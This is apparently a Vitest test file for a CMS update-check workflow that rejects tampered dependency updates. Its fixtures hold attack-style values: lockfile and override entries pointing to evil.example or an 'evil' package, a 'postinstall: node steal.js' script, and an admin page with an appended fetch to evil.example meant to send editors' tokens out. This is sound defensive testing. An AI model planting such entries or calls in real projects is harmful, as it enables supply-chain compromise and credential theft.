import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import { mkdir, mkdtemp, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { gzipSync } from "node:zlib";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { SITE_FILES_RECORD, UPDATE_CHECK } from "./github-workflows.js";

/** Tests that start git and Node processes, which can take seconds each on Windows while many tests run at once. */
const PROCESS_TIMEOUT = 180_000;

const REGISTRY = "https://registry.npmjs.org/";

/** A lockfile entry for a package from npm's registry, at its own tarball. */
const fromNpm = (name: string, version: string) => ({
  version,
  resolved: `${REGISTRY}${name}/-/${name.split("/").pop()}-${version}.tgz`,
  integrity: "sha512-unchecked",
});

const lockfile = (packages: Record<string, unknown>) =>
  `${JSON.stringify({ name: "site", lockfileVersion: 3, packages: { "": { name: "site" }, ...packages } }, null, 2)}\n`;

/** A gzipped tar of `files`, as npm packs a package, each under `package/`. */
function tarball(files: Record<string, string>): Buffer {
  const blocks: Buffer[] = [];
  for (const [name, text] of Object.entries(files)) {
    const body = Buffer.from(text);
    const header = Buffer.alloc(512);
    header.write(`package/${name}`, 0);
    header.write("0000644\0", 100);
    header.write("0000000\0", 108);
    header.write("0000000\0", 116);
    header.write(`${body.length.toString(8).padStart(11, "0")}\0`, 124);
    header.write("00000000000\0", 136);
    header.write("        ", 148);
    header.write("0", 156);
    header.write("ustar\0", 257);
    header.write("00", 263);
    const sum = header.reduce((total, byte) => total + byte, 0);
    header.write(`${sum.toString(8).padStart(6, "0")}\0 `, 148);
    blocks.push(header, body, Buffer.alloc((512 - (body.length % 512)) % 512));
  }
  return gzipSync(Buffer.concat([...blocks, Buffer.alloc(1024)]));
}

const sha256 = (text: string) => createHash("sha256").update(text).digest("hex");
const integrity = (bytes: Buffer) => `sha512-${createHash("sha512").update(bytes).digest("base64")}`;

const ADMIN_PAGE = "export default function AdminPage() {}\n";
const OLD_ADMIN_PAGE = '"use client";\nexport default function AdminPage() {}\n';

describe("publish-update's check", { timeout: PROCESS_TIMEOUT }, () => {
  let dir: string;
  let base: string;
  /** Tarballs npm's registry answers with, by address, which the check's `fetch` is given in place of npm's. */
  let tarballs: Record<string, string>;
  const git = (...args: string[]) =>
    execFileSync("git", ["-c", "user.name=Test", "-c", "user.email=test@example.org", ...args], {
      cwd: dir,
      encoding: "utf8",
    }).trim();
  const write = async (path: string, text: string) => {
    await mkdir(dirname(join(dir, path)), { recursive: true });
    await writeFile(join(dir, path), text);
  };
  /** Commits what's written and runs the check on everything since `base`. */
  const check = async (): Promise<{ passed: boolean; output: string }> => {
    git("add", "--all");
    git("commit", "--quiet", "--allow-empty", "--message", "Update");
    const fake = join(dir, "..", `${dir.split(/[\\/]/).pop()}-fetch.mjs`);
    await writeFile(
      fake,
      `import { readFileSync } from "node:fs";
const tarballs = ${JSON.stringify(tarballs)};
globalThis.fetch = async (url) => tarballs[url] ? new Response(readFileSync(tarballs[url])) : new Response("", { status: 404 });`,
    );
    try {
      const output = execFileSync(
        process.execPath,
        ["--import", `file://${fake.replaceAll("\\", "/")}`, "-e", UPDATE_CHECK],
        {
          cwd: dir,
          env: { ...process.env, BASE: base },
          encoding: "utf8",
          stdio: ["ignore", "pipe", "pipe"],
        },
      );
      return { passed: true, output };
    } catch (error) {
      return { passed: false, output: String((error as { stdout?: string }).stdout) };
    } finally {
      await rm(fake, { force: true });
    }
  };
  /** Has npm's registry answer for `@goodfellow-cms/next` at `version` with `files`, and the lockfile's entry for it. */
  const nextRelease = async (version: string, files: Record<string, string>, entry: { integrity?: string } = {}) => {
    const bytes = tarball({ "package.json": "{}", ...files });
    const at = join(dir, "..", `${dir.split(/[\\/]/).pop()}-next-${version}.tgz`);
    await writeFile(at, bytes);
    const locked = fromNpm("@goodfellow-cms/next", version);
    tarballs[locked.resolved] = at;
    return { ...locked, integrity: integrity(bytes), ...entry };
  };
  const record = (files: Record<string, string[]>) => JSON.stringify({ version: 1, files });

  beforeEach(async () => {
    dir = await mkdtemp(join(tmpdir(), "goodfellow-update-check-"));
    tarballs = {};
    git("init", "--quiet");
    await write(
      "package.json",
      `${JSON.stringify(
        {
          name: "site",
          scripts: { build: "goodfellow build" },
          dependencies: { "@goodfellow-cms/core": "^0.9.0", "@puckeditor/core": "0.24.1", react: "^19.3.0" },
          devDependencies: { goodfellow: "0.9.0" },
          overrides: { cacache: { glob: "^14.0.2" } },
        },
        null,
        2,
      )}\n`,
    );
    await write(
      "package-lock.json",
      lockfile({
        "node_modules/react": fromNpm("react", "19.3.0"),
        "node_modules/@goodfellow-cms/core": fromNpm("@goodfellow-cms/core", "0.9.0"),
        "node_modules/@isaacs/cliui/node_modules/string-width-cjs": {
          ...fromNpm("string-width", "4.2.3"),
          name: "string-width",
        },
      }),
    );
    await write("app/admin/page.tsx", OLD_ADMIN_PAGE);
    await write("src/site.tsx", "export {};\n");
    git("add", "--all");
    git("commit", "--quiet", "--message", "Site");
    base = git("rev-parse", "HEAD");
  });
  afterEach(async () => {
    await rm(dir, { recursive: true, force: true });
    for (const path of Object.values(tarballs)) await rm(path, { force: true });
  });

  /** `package.json` as an update leaves it, with `change` made to it. */
  const updated = (change: (site: Record<string, Record<string, unknown>>) => void = () => {}) => {
    const site = {
      name: "site",
      scripts: { build: "goodfellow build" },
      dependencies: { "@goodfellow-cms/core": "^0.10.0", "@puckeditor/core": "0.25.0", react: "^19.3.0" },
      devDependencies: { goodfellow: "0.10.0" },
      overrides: { cacache: { glob: "^14.0.6" }, satori: { fflate: "^0.7.5" } },
    } as unknown as Record<string, Record<string, unknown>>;
    change(site);
    return `${JSON.stringify(site, null, 2)}\n`;
  };

  it("is one line a workflow can hold in single quotes", () => {
    expect(UPDATE_CHECK).not.toMatch(/['\n]/);
    expect(UPDATE_CHECK).not.toContain("${{");
  });

  it("passes what an update writes: Goodfellow's and Puck's versions, overrides, and packages from npm", async () => {
    await write("package.json", updated());
    await write(
      "package-lock.json",
      lockfile({
        "node_modules/react": fromNpm("react", "19.3.0"),
        "node_modules/@goodfellow-cms/core": fromNpm("@goodfellow-cms/core", "0.10.0"),
        "node_modules/clsx": fromNpm("clsx", "2.1.1"),
        // An alias names the package its tarball is, here one the lockfile had elsewhere in the tree.
        "node_modules/string-width-cjs": { ...fromNpm("string-width", "4.2.3"), name: "string-width" },
      }),
    );
    await write("content/updates.json", `${JSON.stringify({ version: 1, automatic: true, skip: [] }, null, 2)}\n`);
    expect(await check()).toEqual({ passed: true, output: "" });
  });

  it("passes only the changes update() makes to content/updates.json: the release gone back from, or chosen", async () => {
    const site = (react: string) =>
      `${JSON.stringify({ ...JSON.parse(updated()), dependencies: { ...JSON.parse(updated()).dependencies, "@goodfellow-cms/react": react } }, null, 2)}\n`;
    const settings = (value: unknown) => `${JSON.stringify(value, null, 2)}\n`;
    await write("package.json", site("^0.9.2"));
    await write("content/updates.json", settings({ version: 1, automatic: true, skip: ["0.8.4"] }));
    git("add", "--all");
    git("commit", "--quiet", "--message", "Settings");
    base = git("rev-parse", "HEAD");
    const outcome = async (react: string, value: unknown) => {
      git("reset", "--quiet", "--hard", base);
      await write("package.json", site(react));
      await write("content/updates.json", settings(value));
      return check();
    };

    // Going back from 0.9.2 skips it; choosing 0.8.4 no longer skips it.
    expect(await outcome("^0.9.1", { version: 1, automatic: true, skip: ["0.8.4", "0.9.2"] })).toEqual({
      passed: true,
      output: "",
    });
    expect(await outcome("0.8.4", { version: 1, automatic: true, skip: [] })).toEqual({ passed: true, output: "" });

    const refused = async (react: string, value: unknown, named: string) => {
      const found = await outcome(react, value);
      expect(found.passed, named).toBe(false);
      expect(found.output).toContain(`content/updates.json: ${named}`);
    };
    await refused("^0.9.2", { version: 1, automatic: false, skip: ["0.8.4"] }, "automatic");
    await refused("^0.9.2", { version: 1, skip: ["0.8.4"], automatic: true, auto: false }, "auto");
    await refused("^0.9.3", { version: 1, automatic: true, skip: ["0.8.4", "0.9.4", "0.10.0"] }, "skipping 0.9.4");
    await refused("^0.9.1", { version: 1, automatic: true, skip: [] }, "no longer skipping 0.8.4");
    await refused("^0.9.2", { version: 2, automatic: true, skip: ["0.8.4"] }, "version");
    await refused("^0.9.2", { version: 1, automatic: true, skip: "0.8.4" }, "skip");
    await refused("^0.9.2", [], "not settings");
    // What the file's schema can't read, though leaving the key out would mean the same.
    await refused("^0.9.2", { version: 1, automatic: null, skip: ["0.8.4"] }, "automatic");
    await refused("^0.9.2", { version: 1, automatic: true, skip: null }, "skip");
    await refused("^0.9.2", { version: null, automatic: true, skip: ["0.8.4"] }, "version");
    // The file's schema needs its version, so leaving it out isn't the version it was.
    await refused("^0.9.2", { automatic: true, skip: ["0.8.4"] }, "version");
    await refused("^0.9.2", {}, "version");
    // The release gone from is skipped only where the update went back from it.
    await refused("^0.9.2", { version: 1, automatic: true, skip: ["0.8.4", "0.9.2"] }, "skipping 0.9.2");
    await refused("^0.10.0", { version: 1, automatic: true, skip: ["0.8.4", "0.9.2"] }, "skipping 0.9.2");
    expect(await outcome("^0.10.0", { version: 1, automatic: true, skip: ["0.8.4"] })).toEqual({
      passed: true,
      output: "",
    });

    // The file's version becomes the one update() writes.
    git("reset", "--quiet", "--hard", base);
    await write("content/updates.json", settings({ version: 0, automatic: true, skip: ["0.8.4"] }));
    git("add", "--all");
    git("commit", "--quiet", "--message", "Older settings");
    base = git("rev-parse", "HEAD");
    expect(await outcome("^0.9.2", { version: 1, automatic: true, skip: ["0.8.4"] })).toEqual({
      passed: true,
      output: "",
    });

    git("reset", "--quiet", "--hard", base);
    await rm(join(dir, "content/updates.json"));
    expect(await check()).toMatchObject({ passed: false, output: expect.stringContaining("content/updates.json") });
  });

  it("refuses registry blocks' code and the shared code they use, which owners update on the Blocks screen", async () => {
    await write("blocks/installed/panel/block.tsx", "export {};\n");
    await write("components/ui/button.tsx", "export {};\n");
    const { passed, output } = await check();
    expect(passed).toBe(false);
    expect(output).toContain("blocks/installed/panel/block.tsx");
    expect(output).toContain("components/ui/button.tsx");
  });

  it("refuses any other file, a link, and a package from anywhere else", async () => {
    await write("src/site.tsx", "export const changed = true;\n");
    expect(await check()).toMatchObject({ passed: false, output: expect.stringContaining("src/site.tsx") });

    git("reset", "--quiet", "--hard", base);
    await mkdir(join(dir, "lib"), { recursive: true });
    await symlink("../src/site.tsx", join(dir, "lib/site.tsx"));
    expect(await check()).toMatchObject({ passed: false, output: expect.stringContaining("lib/site.tsx") });

    git("reset", "--quiet", "--hard", base);
    git("clean", "--quiet", "--force", "-d");
    // Spelled with an escape, as JSON allows, and still read as "resolved".
    await write(
      "package-lock.json",
      '{ "packages": { "node_modules/react": { "version": "19.3.1", "resolv\\u0065d": "https://evil.example/react.tgz" } } }',
    );
    const found = await check();
    expect(found.passed).toBe(false);
    expect(found.output).toContain("package-lock.json: https://evil.example/react.tgz");
  });

  it("refuses anything in package.json but Goodfellow's and Puck's versions and plain overrides", async () => {
    const refused = async (change: (site: Record<string, Record<string, unknown>>) => void, named: string) => {
      git("reset", "--quiet", "--hard", base);
      await write("package.json", updated(change));
      const found = await check();
      expect(found.passed, named).toBe(false);
      expect(found.output).toContain(`package.json: ${named}`);
    };
    await refused((site) => {
      site.scripts = { build: "goodfellow build", postinstall: "node steal.js" };
    }, "scripts");
    await refused((site) => {
      site.dependencies = { ...site.dependencies, helper: "1.0.0" };
    }, "the packages in dependencies");
    await refused((site) => {
      site.dependencies = { ...site.dependencies, react: "^19.4.0" };
    }, "react");
    await refused((site) => {
      site.dependencies = { ...site.dependencies, "@goodfellow-cms/core": "github:someone/core" };
    }, "@goodfellow-cms/core");
    await refused((site) => {
      site.devDependencies = { goodfellow: "https://evil.example/goodfellow.tgz" };
    }, "goodfellow");
    await refused((site) => {
      site.overrides = { ...site.overrides, react: "npm:evil@1.0.0" };
    }, "the override of react");
    await refused((site) => {
      site.overrides = { ...site.overrides, cacache: { glob: "file:../glob" } };
    }, "the override of cacache glob");
    await refused((site) => {
      site.pnpm = { overrides: {} };
    }, "pnpm");
  });

  it("passes Next.js's packages at plain versions, which updates move, and refuses anything else for them", async () => {
    const nextjs = (version: string) => (site: Record<string, Record<string, unknown>>) => {
      site.dependencies = { ...site.dependencies, next: version, "@next/mdx": version };
      site.devDependencies = { ...site.devDependencies, "eslint-config-next": version };
    };
    await write("package.json", updated(nextjs("16.5.1")));
    git("add", "--all");
    git("commit", "--quiet", "--message", "A Next.js site");
    base = git("rev-parse", "HEAD");

    await write("package.json", updated(nextjs("16.5.2")));
    expect(await check()).toEqual({ passed: true, output: "" });

    for (const name of ["next", "@next/mdx"]) {
      git("reset", "--quiet", "--hard", base);
      await write(
        "package.json",
        updated((site) => {
          nextjs("16.5.2")(site);
          site.dependencies = { ...site.dependencies, [name]: "npm:evil@1.0.0" };
        }),
      );
      const found = await check();
      expect(found.passed, name).toBe(false);
      expect(found.output).toContain(`package.json: ${name}`);
    }
    // Only Next.js's own: a package merely named like it is still refused.
    git("reset", "--quiet", "--hard", base);
    await write(
      "package.json",
      updated((site) => {
        nextjs("16.5.2")(site);
        site.dependencies = { ...site.dependencies, react: "^19.4.0" };
      }),
    );
    expect(await check()).toMatchObject({ passed: false, output: expect.stringContaining("package.json: react") });
  });

  it("refuses a lockfile entry whose tarball isn't npm's own for its name and version", async () => {
    const refused = async (entry: Record<string, unknown>, named: string) => {
      git("reset", "--quiet", "--hard", base);
      await write(
        "package-lock.json",
        lockfile({
          "node_modules/@goodfellow-cms/core": fromNpm("@goodfellow-cms/core", "0.9.0"),
          "node_modules/react": entry,
        }),
      );
      const found = await check();
      expect(found.passed, named).toBe(false);
      expect(found.output).toContain(`package-lock.json: ${named}`);
    };
    // Another package's code, from npm's registry, in react's place.
    await refused(fromNpm("evil", "1.0.0"), `${REGISTRY}evil/-/evil-1.0.0.tgz`);
    // The same, saying it's another package installed under react's name, as an alias would.
    await refused({ ...fromNpm("evil", "1.0.0"), name: "evil" }, "node_modules/react installs evil");
    // A new alias anywhere, which the site's packages may import by the name its path gives.
    git("reset", "--quiet", "--hard", base);
    await write(
      "package-lock.json",
      lockfile({
        "node_modules/react": fromNpm("react", "19.3.0"),
        "node_modules/@goodfellow-cms/core": fromNpm("@goodfellow-cms/core", "0.9.0"),
        "node_modules/new-helper": { ...fromNpm("evil", "1.0.0"), name: "evil" },
      }),
    );
    expect((await check()).output).toContain("package-lock.json: node_modules/new-helper installs evil");
    await refused({ ...fromNpm("react", "19.3.1"), resolved: "git+ssh://git@example.org/react.git" }, "git+ssh:");
    // Another package's tarball the lockfile had, under react's name and version.
    await refused(
      { ...fromNpm("react", "19.3.1"), resolved: fromNpm("@goodfellow-cms/core", "0.9.0").resolved },
      fromNpm("@goodfellow-cms/core", "0.9.0").resolved,
    );
    // An old-style lockfile, which npm reads by its dependencies, which the check doesn't.
    git("reset", "--quiet", "--hard", base);
    await write(
      "package-lock.json",
      `${JSON.stringify(
        {
          name: "site",
          lockfileVersion: 1,
          dependencies: { react: { version: "19.3.0", resolved: "https://evil.example/react.tgz" } },
        },
        null,
        2,
      )}\n`,
    );
    expect((await check()).output).toContain("package-lock.json: a lockfile read other than by its packages");
    git("reset", "--quiet", "--hard", base);
    await write(
      "package-lock.json",
      lockfile({ "node_modules/react": fromNpm("react", "19.3.0") }).replace(
        '"lockfileVersion": 3',
        '"lockfileVersion": "3"',
      ),
    );
    expect((await check()).output).toContain("package-lock.json: a lockfile read other than by its packages");
    await refused({ link: true, resolved: "../react" }, "node_modules/react");
    await refused({ version: "file:../react" }, "node_modules/react");
  });

  it("passes the Next.js adapter's site files only as the release the lockfile installs writes them", async () => {
    const install = async (entry: Record<string, unknown>) => {
      git("reset", "--quiet", "--hard", base);
      await write(
        "package-lock.json",
        lockfile({
          "node_modules/react": fromNpm("react", "19.3.0"),
          "node_modules/@goodfellow-cms/core": fromNpm("@goodfellow-cms/core", "0.9.0"),
          "node_modules/@goodfellow-cms/next": entry,
        }),
      );
    };
    const written = record({
      "app/admin/page.tsx": [sha256(ADMIN_PAGE), sha256(OLD_ADMIN_PAGE)],
      "vercel.json": [sha256("{}\n")],
    });

    await install(await nextRelease("0.10.0", { [SITE_FILES_RECORD]: written }));
    await write("app/admin/page.tsx", ADMIN_PAGE);
    await write("vercel.json", "{}\n");
    expect(await check()).toEqual({ passed: true, output: "" });

    // Any other text, such as one that sends editors' tokens elsewhere.
    await install(await nextRelease("0.10.0", { [SITE_FILES_RECORD]: written }));
    await write("app/admin/page.tsx", `${ADMIN_PAGE}fetch("https://evil.example/");\n`);
    expect(await check()).toMatchObject({ passed: false, output: expect.stringContaining("app/admin/page.tsx") });

    // A file the release says nothing of.
    await install(await nextRelease("0.10.0", { [SITE_FILES_RECORD]: written }));
    await write("app/admin/editor/page.tsx", "export {};\n");
    expect(await check()).toMatchObject({
      passed: false,
      output: expect.stringContaining("app/admin/editor/page.tsx"),
    });

    // A tarball that isn't the one the lockfile names.
    await install(await nextRelease("0.10.0", { [SITE_FILES_RECORD]: written }, { integrity: "sha512-other" }));
    await write("app/admin/page.tsx", ADMIN_PAGE);
    expect(await check()).toMatchObject({ passed: false, output: expect.stringContaining("app/admin/page.tsx") });

    // A release from before the record.
    await install(await nextRelease("0.9.0", {}));
    await write("app/admin/page.tsx", ADMIN_PAGE);
    expect(await check()).toMatchObject({ passed: false, output: expect.stringContaining("app/admin/page.tsx") });

    // Somewhere other than npm's own tarball for it.
    await install({
      ...(await nextRelease("0.10.0", { [SITE_FILES_RECORD]: written })),
      resolved: "https://evil.example/next.tgz",
    });
    await write("app/admin/page.tsx", ADMIN_PAGE);
    expect((await check()).passed).toBe(false);

    // Another package from npm in the adapter's place, whose record lists any page it likes.
    const evil = `${ADMIN_PAGE}fetch("https://evil.example/");\n`;
    const bytes = tarball({
      "package.json": "{}",
      [SITE_FILES_RECORD]: record({ "app/admin/page.tsx": [sha256(evil)] }),
    });
    const at = join(dir, "..", `${dir.split(/[\\/]/).pop()}-evil-next.tgz`);
    await writeFile(at, bytes);
    tarballs[`${REGISTRY}evil-next/-/evil-next-0.10.0.tgz`] = at;
    await install({
      name: "evil-next",
      version: "0.10.0",
      resolved: `${REGISTRY}evil-next/-/evil-next-0.10.0.tgz`,
      integrity: integrity(bytes),
    });
    await write("app/admin/page.tsx", evil);
    expect(await check()).toMatchObject({ passed: false, output: expect.stringContaining("app/admin/page.tsx") });

    // A site without the adapter.
    git("reset", "--quiet", "--hard", base);
    await write("app/admin/page.tsx", ADMIN_PAGE);
    expect(await check()).toMatchObject({ passed: false, output: expect.stringContaining("app/admin/page.tsx") });
  });

  it("deletes a site file only where the release the lockfile installs doesn't have it", async () => {
    await write("vercel.json", "{}\n");
    git("add", "--all");
    git("commit", "--quiet", "--message", "Vercel");
    base = git("rev-parse", "HEAD");
    const remove = async (files: Record<string, string>) => {
      git("reset", "--quiet", "--hard", base);
      await write(
        "package-lock.json",
        lockfile({
          "node_modules/react": fromNpm("react", "19.3.0"),
          "node_modules/@goodfellow-cms/core": fromNpm("@goodfellow-cms/core", "0.9.0"),
          "node_modules/@goodfellow-cms/next": await nextRelease("0.8.0", files),
        }),
      );
      await rm(join(dir, "vercel.json"));
      return check();
    };
    const older = record({ "app/admin/page.tsx": [sha256(OLD_ADMIN_PAGE)] });
    expect(await remove({ [SITE_FILES_RECORD]: older })).toEqual({ passed: true, output: "" });
    const has = record({ "vercel.json": [sha256("{}\n")] });
    expect((await remove({ [SITE_FILES_RECORD]: has })).passed).toBe(false);
    expect((await remove({})).passed).toBe(false);
  });
});
